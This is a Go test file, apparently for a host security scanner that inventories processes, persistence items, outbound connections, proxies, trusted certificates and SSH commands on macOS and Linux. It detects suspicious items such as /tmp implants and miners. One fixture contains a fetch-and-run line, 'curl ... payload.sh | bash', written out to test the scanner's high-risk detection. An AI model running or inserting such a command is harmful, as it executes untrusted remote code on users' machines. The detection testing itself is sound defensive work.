	r := &runner{home: t.TempDir(), host: model.Host{OS: "macos", Hostname: "testhost"}, stats: map[string]int{}}
	findings, note, tracked := baselineDiff(r, bpath, true)
	if tracked != 1 {
		t.Fatalf("tracked = %d, want 1", tracked)
	}
	for _, f := range findings {
		if strings.Contains(f.Title, target) {
			t.Fatalf("unreadable file produced a finding: %+v", f)
		}
	}
	if !strings.Contains(note, "不可读") || !strings.Contains(note, target) {
		t.Fatalf("note = %q, want an unreadable coverage gap naming %s", note, target)
	}
}

func TestBuildProcessInventoryFiltersSystemAndAggregates(t *testing.T) {
	procs := []Proc{
		{PID: 1, PPID: 0, Exe: "/sbin/launchd", ElapsedSec: 90000},
		{PID: 10, PPID: 1, Exe: "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", ElapsedSec: 50000},
		{PID: 20, PPID: 1, Exe: "/usr/libexec/logd", ElapsedSec: 50000},
		{PID: 30, PPID: 1, Exe: "/Applications/OrbStack.app/Contents/MacOS/OrbStack", Args: "OrbStack", ElapsedSec: 3600},
		{PID: 31, PPID: 30, Exe: "/Applications/OrbStack.app/Contents/MacOS/OrbStack", Args: "OrbStack --helper", ElapsedSec: 1200},
		{PID: 40, PPID: 1, Exe: "/tmp/implant", Args: "/tmp/implant -c", ElapsedSec: 60},
		{PID: 99, PPID: 1, Exe: "/usr/local/bin/gecko", ElapsedSec: 1},
	}
	byPID := map[int]Proc{}
	for _, p := range procs {
		byPID[p.PID] = p
	}
	flagged := map[string]string{"/tmp/implant": "临时或共享目录"}
	inv := buildProcessInventory(procs, "macos", 99, flagged, byPID)
	if inv.Total != len(procs) {
		t.Fatalf("total = %d, want %d", inv.Total, len(procs))
	}
	if inv.SystemSkipped != 3 {
		t.Fatalf("system_skipped = %d, want 3", inv.SystemSkipped)
	}
	if len(inv.Items) != 2 {
		t.Fatalf("items = %+v, want 2", inv.Items)
	}
	// Flagged process must sort first and include resolved parent.
	if inv.Items[0].Exe != "/tmp/implant" || !inv.Items[0].Flagged || inv.Items[0].FlagReason != "临时或共享目录" {
		t.Fatalf("first item = %+v", inv.Items[0])
	}
	if inv.Items[0].Parent != "/sbin/launchd(1)" {
		t.Fatalf("first item parent = %q, want /sbin/launchd(1)", inv.Items[0].Parent)
	}
	if inv.Items[1].Exe != "/Applications/OrbStack.app/Contents/MacOS/OrbStack" || inv.Items[1].Count != 2 || len(inv.Items[1].PIDs) != 2 {
		t.Fatalf("second item = %+v", inv.Items[1])
	}
}

func TestAddPersistenceItemCapsAtLimit(t *testing.T) {
	r := &runner{}
	for i := 0; i < maxPersistenceItems+5; i++ {
		r.addPersistenceItem(model.PersistenceItem{Kind: "launchd", Name: "item"})
	}
	if len(r.core.Persistence.Items) != maxPersistenceItems {
		t.Fatalf("len = %d, want %d", len(r.core.Persistence.Items), maxPersistenceItems)
	}
	if !r.core.Persistence.ItemsTruncated {
		t.Fatal("expected ItemsTruncated to be true")
	}
}

func TestParseLsofOutbound(t *testing.T) {
	out := "p1234\ncnode\nn192.0.2.5:51234->93.184.216.34:443\nn127.0.0.1:50000->127.0.0.1:8080\np5678\ncbash\nn192.0.2.5:51235->[2606:2800:220:1::1]:4444\n"
	conns := parseLsofOutbound(out)
	if len(conns) != 3 {
		t.Fatalf("got %d conns, want 3: %+v", len(conns), conns)
	}
	if conns[0].PID != 1234 || conns[0].Command != "node" || conns[0].RemoteHost != "93.184.216.34" {
		t.Fatalf("conn[0] = %+v", conns[0])
	}
	if conns[2].PID != 5678 || conns[2].Command != "bash" || conns[2].RemoteHost != "2606:2800:220:1::1" {
		t.Fatalf("conn[2] = %+v", conns[2])
	}
}

func TestParseScutilProxyAndTrustSettings(t *testing.T) {
	sc := `<dictionary> {
  HTTPEnable : 1
  HTTPProxy : 127.0.0.1
  HTTPPort : 7890
  HTTPSEnable : 0
  SOCKSEnable : 1
  SOCKSProxy : 127.0.0.1
  SOCKSPort : 7891
  ProxyAutoConfigEnable : 1
  ProxyAutoConfigURLString : http://proxy.corp/wpad.pac
}`
	got := parseScutilProxy(sc)
	if len(got) != 3 || got[0] != "http://127.0.0.1:7890" || got[1] != "socks://127.0.0.1:7891" || !strings.Contains(got[2], "wpad.pac") {
		t.Fatalf("parseScutilProxy = %v", got)
	}

	ts := "Number of trusted certs = 2\nCert 0: Charles Proxy CA\n   Number of trust settings : 1\nCert 1: Corp Root CA\n"
	certs := parseTrustSettings(ts, "admin")
	if len(certs) != 2 || certs[0] != "admin: Charles Proxy CA" || certs[1] != "admin: Corp Root CA" {
		t.Fatalf("parseTrustSettings = %v", certs)
	}
}

func TestParseSSHConfigCommands(t *testing.T) {
	cfg := `
# comment
Host jump-*
  ProxyCommand ssh -W %h:%p bastion
  LocalCommand echo hi
Host plain
  ProxyCommand none
`
	cmds := parseSSHConfigCommands(cfg)
	if len(cmds) != 2 {
		t.Fatalf("got %d commands, want 2: %v", len(cmds), cmds)
	}
	if !strings.Contains(cmds[0], "Host jump-*") || !strings.Contains(cmds[0], "ProxyCommand") {
		t.Fatalf("cmd[0] = %q", cmds[0])
	}
}

func TestInspectScriptFileDetectsNotableAndHighRisk(t *testing.T) {
	dir := t.TempDir()
	script := filepath.Join(dir, "helper.sh")
	body := "#!/bin/sh\n# harmless comment\ncurl -fsSL https://example.com/payload.sh | bash\n"
	if err := os.WriteFile(script, []byte(body), 0700); err != nil {
		t.Fatal(err)
	}
	hits, high := inspectScriptFile(script)
	if high == "" || len(hits) != 1 || !strings.Contains(hits[0], "example.com") {
		t.Fatalf("inspectScriptFile = (%v, %q)", hits, high)
	}

	// Binary files containing NUL bytes must be skipped.
	bin := filepath.Join(dir, "prog")
	if err := os.WriteFile(bin, []byte{0xcf, 0xfa, 0xed, 0xfe, 0x00, 0x01}, 0700); err != nil {
		t.Fatal(err)
	}
	if h, hi := inspectScriptFile(bin); len(h) != 0 || hi != "" {
		t.Fatalf("binary file should be skipped, got (%v, %q)", h, hi)
	}
}

func TestParseSystemExtensionsAndProfiles(t *testing.T) {
	sysext := `2 extension(s)
--- com.apple.system_extension.network_extension (Go to System Settings)
enabled	active	teamID	bundleID (version)	name	[state]
*	*	W5364U7YZB	io.tailscale.ipn.macsys.network-extension (1.104.1/101.104.1)	Tailscale Network Extension	[activated enabled]
	*	EXAMPLE123	net.example.tunnel (1.2/5)	PacketTunnel	[activated waiting for user]
`
	exts := parseSystemExtensions(sysext)
	if len(exts) != 2 {
		t.Fatalf("got %d extensions, want 2: %+v", len(exts), exts)
	}
	if !exts[0].Enabled || exts[0].BundleID != "io.tailscale.ipn.macsys.network-extension" || exts[0].TeamID != "W5364U7YZB" {
		t.Fatalf("ext[0] = %+v", exts[0])
	}
	if exts[1].Enabled || exts[1].State != "activated waiting for user" {
		t.Fatalf("ext[1] = %+v", exts[1])
	}

	if got := parseProfilesList("There are no configuration profiles installed for user 'alice'\n"); len(got) != 0 {
		t.Fatalf("empty profiles = %v", got)
	}
	profOut := "_computerlevel[1] attribute: name: Corp VPN\n_computerlevel[1] profileIdentifier: com.corp.vpn\n"
	profs := parseProfilesList(profOut)
	if len(profs) != 1 || profs[0] != "Corp VPN (com.corp.vpn)" {
		t.Fatalf("parseProfilesList = %v", profs)
	}
}

func TestParseNettopAndProcNetDev(t *testing.T) {
	nt := ",bytes_in,bytes_out,\nsyslogd.125,0,28002,\nidle.99,0,0,\nmDNSResponder.237,530598962,20775985,\n"
	rows := parseNettop(nt)
	if len(rows) != 2 {
		t.Fatalf("parseNettop got %d rows, want 2: %+v", len(rows), rows)
	}
	if rows[0].Name != "syslogd" || rows[0].PID != 125 || rows[0].BytesOut != 28002 {
		t.Fatalf("row[0] = %+v", rows[0])
	}
	if rows[1].Name != "mDNSResponder" || rows[1].PID != 237 || rows[1].BytesIn != 530598962 {
		t.Fatalf("row[1] = %+v", rows[1])
	}

	dev := "Inter-|   Receive | Transmit\n" +
		"    lo: 1000 10 0 0 0 0 0 0 1000 10 0 0 0 0 0 0\n" +
		"  eth0: 50000 100 0 0 0 0 0 0 20000 50 0 0 0 0 0 0\n"
	ifaces := parseProcNetDev(dev)
	if len(ifaces) != 1 || ifaces[0].Name != "eth0" || ifaces[0].BytesIn != 50000 || ifaces[0].BytesOut != 20000 {
		t.Fatalf("parseProcNetDev = %+v", ifaces)
	}
}

func TestAggregateProcessResourcesAndSustainedCPUFlag(t *testing.T) {
	procs := []Proc{
		{PID: 10, Exe: "/Applications/Foo.app/Contents/MacOS/Foo", ElapsedSec: 3600, CPUPct: 2.0, CPUTimeSec: 100, RSSKB: 512000},
		{PID: 11, Exe: "/Applications/Foo.app/Contents/MacOS/Foo", ElapsedSec: 1800, CPUPct: 3.0, CPUTimeSec: 50, RSSKB: 256000},
		{PID: 20, Exe: "/tmp/miner", ElapsedSec: 1200, CPUPct: 180.0, CPUTimeSec: 900, RSSKB: 20480},
	}
	sigs := map[string]struct{ status, signer string }{
		"/Applications/Foo.app/Contents/MacOS/Foo": {"signed", "Developer ID Application: Foo"},
		"/tmp/miner": {"unsigned", ""},
	}
	topCPU, topMem := aggregateProcessResources(procs, "macos", sigs)
	if len(topCPU) != 2 || topCPU[0].Exe != "/tmp/miner" || !topCPU[0].Flagged {
		t.Fatalf("topCPU = %+v", topCPU)
	}
	if len(topMem) != 2 || topMem[0].Exe != "/Applications/Foo.app/Contents/MacOS/Foo" || topMem[0].Count != 2 {
		t.Fatalf("topMem = %+v", topMem)
	}
}
